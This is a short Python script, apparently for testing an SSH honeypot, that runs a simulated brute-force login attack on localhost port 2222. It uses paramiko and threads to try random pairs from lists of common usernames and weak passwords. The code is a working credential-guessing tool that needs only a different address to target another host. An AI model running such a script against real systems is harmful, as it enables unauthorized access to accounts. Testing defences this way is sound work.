import paramiko
import time
import random
import threading

def simulate_brute_force(ip="127.0.0.1", port=2222):
    print(f"[*] Starting SSH brute force on {ip}:{port}")
    
    usernames = ["root", "admin", "postgres", "ubuntu"]
    passwords = ["123456", "password", "admin", "root123", "qwerty"]
    
    def attempt(user, pwd):
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(ip, port, username=user, password=pwd, timeout=2)
            print(f"[+] Success: {user}:{pwd}")
            client.close()
            return True
        except paramiko.AuthenticationException:
            # Expected failure
            pass
        except Exception as e:
            # Might hit tarpit timeout
            pass
        return False

    for _ in range(15):
        user = random.choice(usernames)
        pwd = random.choice(passwords)
        print(f"[*] Trying {user}:{pwd}")
        
        # We spawn in threads because the honeypot might Tarpit us (delaying response)
        threading.Thread(target=attempt, args=(user, pwd)).start()
        time.sleep(random.uniform(0.1, 0.5))
        
    print("[*] Brute force simulation complete")

if __name__ == "__main__":
    simulate_brute_force()
